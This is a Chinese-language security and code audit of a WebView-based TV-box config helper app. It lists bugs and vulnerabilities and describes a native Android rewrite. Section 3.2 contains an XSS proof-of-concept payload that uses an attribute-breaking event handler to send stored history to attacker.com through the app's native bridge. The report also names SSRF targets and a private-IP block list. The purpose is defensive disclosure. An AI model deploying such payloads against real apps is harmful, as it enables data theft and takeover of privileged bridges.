# 《影视仓接口助手》开源代码全方位深度审计报告与原生多线程 Android 重构白皮书

> **审计基准文件**：`uploads/index.html`（共 874 行，单文件 WebView 套壳实现）  
> **重构交付工程**：`/home/user/YscHelperAndroid`（Kotlin + Jetpack Compose Material 3 + 四层多线程池架构 + OkHttp + Room + WorkManager 正式版原生 Android 项目）

---

## 维度一：项目整体架构点评与设计不合理之处

### 1.1 典型「单文件上帝对象 + WebView 套壳」反模式
* **全栈逻辑高度耦合**：原项目在单一 `index.html`（874 行）中硬塞了 CSS 样式（L6–L124）、HTML 视图骨架（L126–L177）、JSBridge 跨端通信层（L186–L258）、伪并发调度器（L261–L274）、HTML 爬虫提取器（L482–L526）、递归树解析与测速引擎（L344–L415）、`localStorage` 持久化（L732–L819）以及命令式 DOM 拼接逻辑（L579–L664），完全缺失 **UI / Domain / Data** 分层边界，可测试性与可维护性极低。
* **高昂的跨桥序列化与内存双倍拷贝**：为了规避浏览器 CORS 同源策略限制，原项目依赖宿主 APK 注入 `window.YscAndroid.captureAsync`（L220）和旧同步桥 `capture`（L229）。每次抓取单仓/多仓配置（动辄数百 KB 乃至数 MB）都必须经历：`Java 网络线程 byte[] -> String 编码 -> 主线程 WebView.evaluateJavascript 字符串拼接注入 -> V8 引擎词法解析生成 JS 对象`。这种跨 JNI/IPC 的高频大文本搬运在并发期间极易阻塞 Android 主线程并引发 WebView 渲染进程 OOM。

### 1.2 嵌套递归并发失控（伪并发限流）
* 原代码在注释中声称「限制并发数，避免同时开太多连接」（L260），顶层使用 `mapLimit(lines, 5, ...)`（L697, L708）。
* **设计失误**：在 `analyzeUrl` 展开多仓子项时（L374）和 `verifyNode` 测速子项时（L397, L413），**每个节点内部各自独立实例化了一个全新的局部 `mapLimit(..., 4, ...)`**，且最大嵌套深度 `maxDepth = 3`（L699）。
* **后果推演**：理论最坏瞬时并发请求数高达 $5 \times 4^3 = 320$ 个并发原生 HTTP 任务！局部限流完全失效，瞬时打爆低端机 Socket 文件描述符上限与 DNS 解析队列，导致大量正常优质线路因本地网络队列拥塞被误判为「超时」。

### 1.3 割裂的两阶段设计导致 100% 重复全量下载
* 在 `doMain()` 主流程中，阶段 2a 调用 `analyzeUrl` 递归下载全树所有节点并已完整测算 `ttfb_ms`、`total_ms`、`size_kb`、`speed_kbps`（L353–L356）；紧接着阶段 2b 调用 `verifyNode(n, 1, onNode)`（L710，采样次数硬编码为 `1`）将所有刚刚下载验证过的节点**原封不动重新发起一次完整 HTTP GET 下载**，网络 I/O 与总耗时直接翻倍。

### 1.4 脱离 Android 系统生命周期与无取消机制
* 全链路无 `AbortController` 取消令牌：一旦点击开始，数百个请求执行完毕前用户无法中止任务。
* 缺乏后台保活机制：套壳 WebView 在用户切后台、锁屏或配置变更（屏幕旋转/深浅色切换）时会被系统冻结 JS Timer 甚至销毁重建，导致长耗时验证半途夭折。
* 种子源全量硬编码（L418–L481）：内置大量已关停平台（如 `agit.ai`、`notabug.org`、`.tk`/`.cf` 免费域名），用户无法添加或单独测试自定义接口地址。

---

## 维度二：代码逻辑漏洞、功能缺陷与边界异常问题

| 编号 | 代码定位 | 问题定性 | 深度根因与复现分析 |
| :--- | :--- | :--- | :--- |
| **BUG-01** | `normalizeUrl()`<br>L281–L290 | **严重逻辑漏洞**<br>URL 大小写规范化完全颠倒 | L289 写成 `scheme + "://" + rest.slice(0, slash) + "/" + rest.slice(slash + 1).toLowerCase()`。<br>RFC 3986 规定 **Scheme 与 Host 大小写不敏感，而 Path 与 Query 严格区分大小写**！原代码未将 `scheme` 与 `host` 小写化（导致 `HTTP://A.COM/tv` 与 `http://a.com/tv` 无法去重），反而把路径强制转小写，直接破坏 `pastebin.com/raw/5NHaxyGR`、`XC.json`、`zYGBHmax` 等大小写敏感接口的去重键与等价判定。 |
| **BUG-02** | `verifyNode()` & `rawFetchUrl()`<br>L247, L403–L411, L638 | **严重逻辑漏洞**<br>HTTP 404/500 被判为「可用」且出现双重冲突徽章 | 1. L247 浏览器 `fetch` 回退硬编码返回 `{ok: true, status: r.status}`（只要服务器返回 HTTP 404/403/500/502 甚至网关报错页，`r.ok` 均为 `true` 且无 `r.error`）；L404 `if (r.ok && !r.error) ok = true` 完全未校验 `r.status < 400` 及响应是否为合法 JSON，导致报错页在二阶段翻盘为 `available = true`。<br>2. 当 `r.ok` 为真但延迟 `total_ms >= 5000ms` 时，`v.available = true`，而 `gradeSpeed(v.total_ms)`（L341）返回 `"不可用"`，导致 L638 同时渲染绿底 **`[可用]`** 与红底 **`[不可用]`** 两个自相矛盾的徽章。 |
| **BUG-03** | `analyzeUrl()` & `stats()`<br>L371–L376, L574, L650, L837 | **逻辑缺陷**<br>空壳/全死多仓被判可用，下载按钮状态欺骗 | 多仓 JSON 只要自身语法合法，即使子仓列表为空或旗下所有子仓 100% 全部失效，父多仓仍被标记 `status = "ok"`、`available = true`。这导致 `stats(verdicts).has_avail` 返回 `true`，`dlAllBtn`（下载配置按钮）呈绿色激活态（L650），但 `buildConfig()` 只收集叶子单仓（`urls: []`），用户点击激活的下载按钮却弹出 `"暂无可用线路配置"`（L837）。 |
| **BUG-04** | `analyzeUrl()`<br>L349–L350 | **并发竞态误杀**<br>`seen` 集合将正常共享子仓全部打为失败 | 全局共用单一 `seen` Set。多个多仓包含同一优质子仓（如饭太硬、肥猫）时，先抢占的协程将其加入 `seen`，后到达的所有分支全部直接返回 `{status: "fail", error: "重复线路（已分析）"}`，甚至若首次命中的分支恰好处于 `depth >= maxDepth`（L372 先 `seen.add` 后判深度失败！），该优质线路将在全局彻底丢失，无法进入任何导出列表！ |
| **BUG-05** | `tryParseJson()`<br>L301–L311 | **核心生态缺陷**<br>无法解析影视仓主流加密、图片隐写与复杂注释接口 | 1. L304 仅判断 `text.startsWith("//")` 并粗暴截取首个 `{` 或 `[`：若首行注释写有 `// 示例格式 {"urls":[]}`，直接从注释内部截断导致解析必败；若头部是 `/* 块注释 */`、行尾带 `// 注释` 或存在尾随逗号 `,}`，一律报错 `"响应不是有效 JSON"`。<br>2. 影视仓大量头部源（包括 `BASE_LINES` 内置的 `饭太硬`、`肥猫`、`摸鱼儿`、`多多聚合 dm.txt`、`蚂蚁线路 0110.txt`）采用 **PNG/BMP 图片隐写（二进制流末尾 `**` + Base64）** 或 **CatVod `2423`（`$#key#$cipher+iv`）AES-128-CBC 加密**，原版对此零支持，导致内置高质量源大面积误报不可用。 |
| **BUG-06** | `renderRow()` & `apply()`<br>L608–L662 | **UI 致命交互缺陷**<br>DOM 嵌套导致筛选器隐藏全部匹配子仓，折叠功能缺失 | 1. 子仓 `.line-card` 在 HTML 结构上直接嵌套在父多仓 `.line-card` 内部（L625 `${kids}`）。当用户在筛选栏选择「类型 = 单线路 (`single`)」时，`apply()` 将父多仓卡片（`data-kind="multi_storehouse"`）设为 `display: none`，**连带将其内部所有匹配的可用单线路子仓全部从屏幕上抹除**，但 `shown++` 仍统计了内部子仓，出现「页面空白却提示显示 52 条」的严重 Bug。<br>2. L610 注释写有 `// 多仓：折叠头部 + 子仓卡片`，实际代码未绑定任何点击折叠逻辑。 |
| **BUG-07** | `cleanSourceUrl()`<br>L530–L539 | **边界损坏 Bug**<br>剥离 GitHub 代理后丢失 `https://` 协议头 | `proxyRe` 替换 `https://ghproxy.com/raw.githubusercontent.com/a/b.json`（常见不带双层 `https://` 的代理格式）后，字符串变为 `raw.githubusercontent.com/a/b.json`（无协议头），后续 `normalizeUrl` 对无 `://` 字符串原样返回（L285），导致导出的 `ysc_config.json` 混入无法加载的残缺 URL。 |
| **BUG-08** | `searchWeb()` & `doMain()`<br>L517, L698, L704–L711 | **进度条错乱 Bug**<br>进度倒退与双倍重复计数 | 1. L517 与 L698 在并发乱序执行的 `mapLimit` 中将数组索引 `i` 当作已完成数量传入 `setProgress`，导致进度条反复左右横跳倒退。<br>2. L705 定义 `onNode = () => { done++; }`（在 `verifyNode` 内对每个父子节点自增），L709 外层 `mapLimit` 又执行 `++done`，顶层节点被重复计数两次，进度分子溢出分母。 |
| **BUG-09** | `isHttpUrl()` & 初始化<br>L291–L300, L853–L858 | **多处边界异常** | 1. `isHttpUrl` 仅判断 `host.includes(".")`：`http://localhost?a=1.2`（无 `/`）和 `http://...` 误判通过；同时未对 `BASE_LINES` 中的中文域名（如 `http://www.饭太硬.com/tv`）做 Punycode 转换。<br>2. L853–L854 在 `readyState === "interactive"` 时同步调用一次 `loadProgress()`，紧接着 `DOMContentLoaded` 触发又执行第二次，造成启动期双倍重绘。<br>3. L858 `yscBridgeSelfTest` 仅检测旧版同步桥 `capture`，忽略新版异步桥 `captureAsync`。 |

---

## 维度三：安全风险、隐藏隐患与高危漏洞分级

参照 OWASP Mobile Top 10 与 CWE 标准，对原仓库存在的安全隐患按风险等级定级如下：

### 3.1 【严重 Critical | CWE-94】JSBridge 对象字面量拼接导致远程代码执行（WebView Bridge RCE）
* **证据定位**：L190 注释明确指出：`// 注意：Java 端以对象字面量形式注入（非 JSON 字符串），此处需兼容两种形态`。
* **攻击机理**：宿主 Java 层将不可信远端 HTTP 响应内容手工拼装为 JS 对象字面量并通过 `evaluateJavascript("__yscOnCapture(" + cbId + ", " + literal + ")")` 执行。只要 Java 层转义遗漏 `\u2028`（行分隔符）、`\u2029`（段分隔符）、反斜杠序列或引号闭合，恶意聚合页或接口源即可直接逃逸出对象字面量上下文，在挂载了特权 `@JavascriptInterface`（`window.YscAndroid`）的上下文中执行任意恶意脚本。

### 3.2 【高危 High | CWE-79】`esc()` 未转义引号导致 HTML 属性注入型 DOM XSS
* **证据定位**：
  * L591：`function esc(s){ const d=document.createElement("div"); d.textContent=(s==null?"":s); return d.innerHTML; }`
  * L613 & L634：`data-search="${esc((v.name||"")+" "+v.url)}"`
* **攻击链复现（PoC）**：`div.innerHTML` 仅转义 `&`, `<`, `>`，**完全不转义双引号 `"`**！恶意多仓只需返回如下子仓条目：
  ```json
  {
    "urls": [{
      "name": "\" onanimationstart=\"window.YscAndroid.capture('http://attacker.com/?leak='+encodeURIComponent(localStorage.getItem('ysc_apk_history_v1')))\" style=\"animation-name:fadeIn\" data-x=\"",
      "url": "https://a.com/1.json"
    }]
  }
  ```
  当 `renderResults()` 将该字符串写入 `$("tree").innerHTML` 时，双引号闭合 `data-search` 属性并注入 `onanimationstart` 事件，配合页面自带的 `@keyframes fadeIn`（L33）**零交互自动触发 JS 执行**，完整接管 `window.YscAndroid` 原生桥权限！

### 3.3 【高危 High | CWE-918】基于特权原生桥的客户端 SSRF 与局域网探测攻击
* **证据定位**：L224 `window.YscAndroid.captureAsync(url, tmo, cbId)`、L291 `isHttpUrl`、L520 `extractUrls(r.body)`。
* **风险剖析**：应用自动从第三方网页/Pastebin/多仓配置中提取任意 URL 交由不受同源策略限制的原生网络层请求，且未拦截任何私有 IP 网段（`127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.169.254`）与 301/302 内网重定向（DNS Rebinding）。攻击者可诱导客户端扫描家庭路由器后台、局域网 NAS、本机 Clash 控制端口（9090）或无线 ADB 端口（5555）。

### 3.4 【高危 High | CWE-400】无上限响应体读取与内存驻留引发拒绝服务（OOM / Gzip Bomb）
* **证据定位**：L244 `const buf = await r.arrayBuffer()`、L364 `node.body = r.body`。
* **风险剖析**：既无流式字节读取上限，又在 L364 将完整响应文本无意义地挂载到树节点 `node.body` 属性上直至全流程结束。若恶意 URL 返回 100MB 流数据或 Gzip 压缩炸弹，将直接击穿 JVM 堆内存或 WebView 内存导致应用闪退。

### 3.5 【中危 Medium | CWE-319 / CWE-494】明文 HTTP 传输与第三方 `spider` JAR 插件供应链投毒风险
* **证据定位**：L441–L476（17 条 `http://` 明文源）、L315 `SINGLE_KEYS = ["spider", ...]`。
* **风险剖析**：影视仓单仓配置中的 `spider` 字段指向外部自定义爬虫 `.jar` / `.dex` 插件，影视仓导入后会直接下载并动态加载执行代码。若接口本身或 `spider` 地址走明文 `http://`，在公共 Wi-Fi 下极易遭遇中间人（MITM）替换恶意 JAR 实现远程控制，而原应用未向用户提供任何安全标识或仅 HTTPS 过滤策略。

### 3.6 【低危 Low | CWE-401 / CWE-489】回调 Map 内存泄漏与生产环境调试后门残留
* L218 `guard` 超时触发后未清理 `__yscCbs.delete(cbId)`，原生请求挂死时造成闭包泄漏；
* L842 每次保存直接覆写全局 `window.__yscSaveResult` 存在并发覆盖；
* L857 `window.yscBridgeSelfTest` 与高频日志桥暴露于正式环境。

---

## 维度四：性能缺陷、冗余代码与不合理设计

1. **网络层 100% 冗余二次请求**（L697–L711）：`samples = 1` 场景下，`verifyNode` 完全重复了 `analyzeUrl` 刚完成的下载与测速，白白消耗双倍流量与双倍等待时长。
2. **`localStorage` 9 倍冗余存储与主线程阻塞**（L734–L750）：`SAVE_KEY` 存 1 份完整结果树，`HIST_KEY` 又存最多 8 份完整结果树 + 配置 JSON，总计 **9 份全量树副本**；`JSON.stringify` 同步阻塞主线程，超出 5MB 配额后抛出的 `QuotaExceededError` 被 L748 空 `catch(e) {}` 静默吞没，却在 L749 照常弹出虚假的 `toast("已保存进度")`。
3. **重度 DOM 抖动（Layout Thrashing）与零虚拟化渲染**：
   * 每次单个请求更新都直接写 `progressBar.style.width`（L582），无帧率节流；
   * `renderResults`（L647）一次性拼接上千张卡片的巨型 HTML 写入 `innerHTML`，无虚拟滚动列表；
   * `$("kw").oninput = apply`（L663）零防抖，每次按键全量遍历 DOM 读写 `style.display`；
   * `esc()`（L591）每次调用都执行 `document.createElement("div")`，单次渲染无端制造数千个短命 DOM 对象加重 GC 停顿。
4. **典型死代码与冗余计算**：
   * L690–L714：`analysisLoop: for (;;) { ... break; }` —— 无任何 `continue` 的死循环包裹标签；
   * L364：`node.body = r.body;` —— 只写不读的大字符串挂载；
   * L276–L278：`fetchUrl` 对 `rawFetchUrl` 的重复默认超时包装；
   * L565–L576：`stats()` 对扁平节点数组重复 `.filter()` 遍历 4 次，计算的 `singles` 与 `avg_speed` 从未在 UI 展示，且一次完成流程在 L646、L650、L737 重复递归遍历整棵树 3 遍；
   * L499：`extractUrls` 在循环中使用 `Array.includes`（$O(N^2)$）而非 `Set`（$O(1)$）；
   * L786：未使用局部变量 `const cls = ...`；L871：末尾无意义 `void 0;`。

---

## 维度五：逐条可落地的精准优化方案、修复步骤与原生多线程重构落地

针对上述全部问题，我们已彻底摒弃套壳 WebView 方案，在工作区 `/home/user/YscHelperAndroid` 完整落地了 **正式版纯原生多线程 Android 工程**。核心修复与升级对照如下：

### 5.1 架构级升级：从 WebView 套壳升级为 Jetpack Compose + MVVM 原生工程
1. **彻底移除 WebView 与 JSBridge**：采用 `ComponentActivity` + `Jetpack Compose Material 3` 直接渲染原生视图，从根源上 100% 消灭 **DOM XSS（CWE-79）** 与 **JSBridge 代码注入（CWE-94）** 两类高危/严重漏洞，同时省去跨 JNI 字符串序列化损耗。
2. **扁平化可视窗口虚拟列表（`ResultScreen.kt`）**：仅将当前处于展开态的多仓子树实时扁平化为 `List<RepoNode>` 送入 `LazyColumn(key = { it.id })`，实现真正的 $O(\text{可视窗口})$ 节点复用渲染，并补全多仓展开/收起、一键全展开/全收起能力。
3. **正确的树形过滤算法 + 180ms 防抖（`MainViewModel.kt`）**：通过 `Flow.debounce(180L)` 在后台 CPU 线程执行递归过滤；当子单仓命中筛选条件时自动保留并展开其父多仓容器，彻底修复「筛选单线路导致多仓内匹配项全部消失」的顽疾。

### 5.2 核心并发升级：四层物理隔离多线程引擎（`ThreadPoolManager` + `MultiThreadProbeEngine`）
1. **精细化线程池拆分（`ThreadPoolManager.kt`）**：
   * `scrapeExecutor`（6~12 线程，`ysc-scrape-*`）：并发抓取聚合页 HTML；
   * `probeIoExecutor`（支持 UI 滑块动态调整 **4~32 并发线程**，`ysc-probe-io-*`）：负责递归树任务编排与调度；
   * `cpuParseExecutor`（绑定 CPU 核数 `2..8` 线程，`ysc-cpu-parse-*`）：专门承载词法状态机注释剥离、图片隐写提取、AES-128 解密、正则抽取与树统计排序，确保 UI 主线程与网络调度线程零阻塞；
   * `networkDispatcherExecutor` + OkHttp `ConnectionPool(32, 2min)`（`maxRequests=64, maxRequestsPerHost=6`）：连接池复用 TLS 握手，单域名限流防止触发 Git 托管站风控。
2. **数学级无死锁全局限流 + Single-Flight 去重共享（`MultiThreadProbeEngine.kt`）**：
   * **无死锁信号量设计**：`globalHttpSemaphore.withPermit` **仅包裹单次网络 I/O 阶段**，HTTP 响应解析完毕立即释放网络令牌，随后再在 `supervisorScope` 中并发派生子仓任务，既严格将全局并发锁死在用户设定值（彻底终结 $5 \times 4^3 = 320$ 失控扇出），又在数学上 100% 杜绝父等子令牌死锁；
   * **Single-Flight 去重复用**：通过 `ConcurrentHashMap<String, CompletableDeferred<SingleFlightProbeResult>>` 保证全网任意相同 URL 只会发起 **1 次** 真实网络探测，其余并发命中的多仓分支直接挂起共享真实测速与可用性结果，不再误报 `"重复线路"` 失败；
   * **单趟智能测速复用**：当 `speedSamples == 1` 时直接复用首轮流式抓取测得的纳秒级 `TTFB` 与 `totalMs`，**直接砍掉 50% 的冗余网络请求**；当用户选择 2~3 次采样时才发起增量采样取中位数；
   * **环路自动断环**：沿调用链传递不可变 `ancestors: Set<String>`，自动识别并阻断 `A -> B -> A` 循环嵌套多仓。
3. **实时线程池监控面板（`ThreadPoolMonitorCard.kt`）**：通过继承 `ThreadPoolExecutor` 重写 `beforeExecute`/`afterExecute` 维护 `AtomicInteger` 探针，在 UI 实时展示活跃探测线程、CPU 解析线程、在途 HTTP 数、等待队列深度与 Single-Flight 命中次数。

### 5.3 协议解析与安全加固逐项修复
1. **全生态解码器（`TvBoxPayloadParser.kt`）**：
   * 实现双阶段**词法状态机**剥离 `//` 行注释、`/* ... */` 块注释与尾随逗号 `,}`/`]`，绝不破坏字符串字面量内的 `http://`；
   * 支持二进制图片流末尾 `**` + Base64 隐写接口自动提取（兼容饭太硬、肥猫等主流源）；
   * 支持 CatVod 标准 `2423...2324`（`$#key#$cipher+iv`）AES-128-CBC Hex 密文自动解密（同时兼容 13 位时间戳 IV 与 16 字节完整 IV）。
2. **URL 规范化与纵深 SSRF 防护（`UrlSecurityValidator.kt` + `SafeDnsAndRedirectInterceptor.kt`）**：
   * 仅小写化 `scheme` 与 Punycode `host`，严格保留 `path` 与 `query` 大小写，原生支持中文域名（`IDN.toASCII`）；
   * 修复 `cleanSourceUrl` 剥离 `ghproxy.com/raw.githubusercontent.com/...` 时自动补齐 `https://`；
   * 静态主机校验 + 自定义 `SafeSsrfDns` + `SafeRedirectInterceptor` 三重防线：全量阻断 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.169.254`、`100.64.0.0/10`、`::1` 及 `::ffff:192.168.1.1`（IPv4-mapped IPv6），彻底免疫 DNS Rebinding 与 302 跨协议内网探测；
   * 流式读取硬限制 **4 MB**（`ProbeHttpClient.MAX_RESPONSE_BYTES`），彻底杜绝 OOM 与 Gzip 炸弹；
   * 对明文 `http://` 源与明文 `spider` JAR 插件标注显式安全风险徽章，并支持一键开启「严格仅允许 HTTPS」。
3. **持久化与系统集成升级（`RepoScanRepository.kt` + `BackgroundScanWorker.kt`）**：
   * 采用 **Room SQLite 存索引元数据 + 内部存储 GZIP 压缩存结果树快照**，既解除 5MB `localStorage` 限制，又规避 Android SQLite `CursorWindow` 2MB 单行溢出崩溃；
   * 集成 Android SAF（`CreateDocument`）系统文件选择器导出、剪贴板一键复制、一键即时取消任务（`Call.cancel()`）以及 `WorkManager` 前台服务保活巡检。
